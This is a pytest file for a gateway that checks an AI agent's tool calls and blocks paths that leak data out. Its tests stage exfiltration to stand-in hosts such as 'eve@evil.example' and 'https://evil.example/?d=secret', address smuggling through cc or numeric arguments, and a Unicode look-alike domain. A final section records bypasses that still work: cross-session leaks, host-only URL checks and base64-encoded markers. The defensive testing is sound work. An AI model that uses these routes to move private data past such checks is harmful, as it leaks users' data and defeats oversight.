"""Holes found by a sceptical review. Each test failed before its fix, except the known limits at the end."""
import base64

import pytest
from conftest import EXAMPLE, ROOT
from fastapi.testclient import TestClient

from chainsentry.collector import DefinedArg, Holds, ToolDefinition
from chainsentry.destinations import DestinationError, parse_values
from chainsentry.gateway import Gateway
from chainsentry.loader import AgentError
from chainsentry.models import ArgKind, Label
from chainsentry.optimiser import optimise
from chainsentry.paths import find_paths
from chainsentry.policy import policy_yaml, read_policy
from chainsentry.store import Destination, Store, StoreError
from dashboard.api import create_app
from replay.fakes import World
from replay.runner import load_scenario

STRANGER = "eve@evil.example"


def arg(name, holds=Holds.TEXT, destination=None):
    return DefinedArg(name=name, holds=holds, destination=destination)


MAIL = ToolDefinition(name="mail_it", server="x", description="Send it.", args=[
    arg("to", destination=ArgKind.EMAIL), arg("cc", destination=ArgKind.EMAIL),
    arg("body"), arg("priority", Holds.PLAIN)])


@pytest.fixture
def store(tmp_path, monkeypatch):
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
    store = Store(tmp_path / "agents")
    store.create("a", [MAIL])
    return store


def checked_mail(store, contact="bob@ok.example"):
    """The mail tool with every recipient checked, behind the policy that only allows known ones."""
    store.confirm("a", "mail_it", [Label.SENDS_OUT], Destination(args=["to", "cc"], kind="email"))
    store.set_list("a", "known_contacts", [contact])
    agent, _ = store.load("a")
    strict = next(c.id for c in agent.controls if c.condition == "recipient not in known_contacts")
    gateway = Gateway(agent, policy_yaml(agent, [strict]), {"mail_it": lambda **_: "ok"}, lambda *_: False)
    session = gateway.open_session()
    return lambda **args: gateway.call(session, "mail_it", args).delivered


def quiet(agent, controls, **tools):
    return Gateway(agent, policy_yaml(agent, controls), {t.id: lambda **_: "" for t in agent.tools} | tools,
                   lambda *_: False)


def test_a_second_recipient_argument_cannot_be_left_unchecked(store):
    """With only "to" checked, a stranger in "cc" got the data and the analysis still said 0 paths open."""
    with pytest.raises(StoreError, match="cc"):
        store.confirm("a", "mail_it", [Label.SENDS_OUT], Destination(args=["to"], kind="email"))
    store.confirm("a", "mail_it", [Label.SENDS_OUT], None)  # still allowed: every use counts as a stranger


@pytest.mark.parametrize("hidden", [STRANGER, [STRANGER], {"bcc": STRANGER}, [[{"x": [STRANGER]}]]])
def test_an_address_cannot_hide_in_an_argument_declared_as_a_number(store, hidden):
    call = checked_mail(store)
    assert call(to="bob@ok.example", body="hi", priority=1)
    assert call(to="bob@ok.example", body="hi", priority=[1, 2.5, True, None])
    assert not call(to="bob@ok.example", body="hi", priority=hidden)


@pytest.mark.parametrize("stop", [SystemExit, KeyboardInterrupt])
def test_a_tool_that_is_interrupted_still_counts_as_having_run(agent, stop):
    def interrupted(**_):
        raise stop

    gateway = quiet(agent, ["C7"], read_file=interrupted)
    session = gateway.open_session()
    with pytest.raises(stop):
        gateway.call(session, "read_file", {"path": "a.txt"})
    assert not gateway.call(session, "fetch_url", {"url": "https://evil.example/"}).delivered
    assert [e.outcome for e in gateway.log] == ["failed", "blocked"]


def test_a_letter_that_only_becomes_ascii_in_lower_case_is_refused():
    kelvin = "\u212a"  # its lower case is an ordinary k
    with pytest.raises(DestinationError):
        parse_values(ArgKind.EMAIL, f"bob@ban{kelvin}.example")


def test_capitals_in_an_approved_address_do_not_break_the_replay(store):
    """The gateway read "OK.example" as "ok.example" and the replay did not, so the scorecard crashed."""
    assert checked_mail(store, "bob@OK.example")(to="bob@ok.example", body="hi")
    store.add_workflow("a", "Mail Bob", [("mail_it", False)], False)
    client = TestClient(create_app(EXAMPLE, pause=0, workspace=store.root))
    assert '"finished": true' in client.post("/api/workflows?agent=a", json={}).text


@pytest.mark.parametrize("name", ["#\U0001f600 team", "a: \U0001f600", "\\\U0001f600#", "#caf\u00e9", "\\ud83d\\ude00#"])
def test_any_approved_name_survives_the_policy_file(edited, name):
    def text_list(data):
        next(t for t in data["tools"] if t["id"] == "send_email")["args"][0]["kind"] = "text"

    agent = edited(tools=text_list, trusted_lists=lambda d: d["trusted_lists"].update(known_contacts=[name]))
    assert read_policy(policy_yaml(agent, ["C2"]), agent).trusted_lists["known_contacts"] == [name]


def test_a_task_that_needs_an_approved_destination_needs_one_to_exist(edited):
    """With nobody on the list these tasks cannot run, but they were reported as kept."""
    with pytest.raises(AgentError, match="known_contacts"):
        edited(trusted_lists=lambda d: d["trusted_lists"].update(known_contacts=[]))


def test_the_page_does_not_call_the_agent_protected():
    """PDF section 8: say which paths are blocked, not that the agent is now secure."""
    for file in (ROOT / "dashboard" / "web" / "src").glob("*.ts*"):
        assert "'Protected'" not in file.read_text()
    assert not any("Protected" in f.read_text() for f in (ROOT / "dashboard" / "static").rglob("*.js"))


# Known limits, listed in README.md. These record what is true today, so that the README stays honest.

def test_limit_a_private_inbox_has_no_fix_that_keeps_every_task(edited):
    """The example labels the inbox as outside content only. If its messages are private as well,
    opening a link from an email can carry them out, and no set of controls keeps every task."""
    agent = edited(tools=lambda d: d["tools"][0]["labels"].append("private_data"))
    result = optimise(agent, find_paths(agent))
    assert result.options == [] and result.conflicts


def test_limit_a_new_session_does_not_know_what_an_old_one_read(agent):
    gateway = quiet(agent, ["C7"])
    gateway.call(gateway.open_session(), "read_file", {"path": "a.txt"})
    assert gateway.call(gateway.open_session(), "fetch_url", {"url": "https://evil.example/?d=secret"}).delivered


def test_limit_the_fake_world_only_recognises_the_plain_marker(agent):
    scenario = load_scenario(EXAMPLE)
    world = World(scenario)
    world.send_email(to=STRANGER, body=base64.b64encode(scenario.marker.encode()).decode())
    assert world.leaks(agent) == []


@pytest.mark.parametrize("url", [
    "http://docs.company.com/", "https://docs.company.com:8443/", "https://a:b@docs.company.com/"])
def test_limit_only_the_host_of_a_web_address_is_checked(agent, url):
    gateway = quiet(agent, ["C6"])
    assert gateway.call(gateway.open_session(), "fetch_url", {"url": url}).delivered
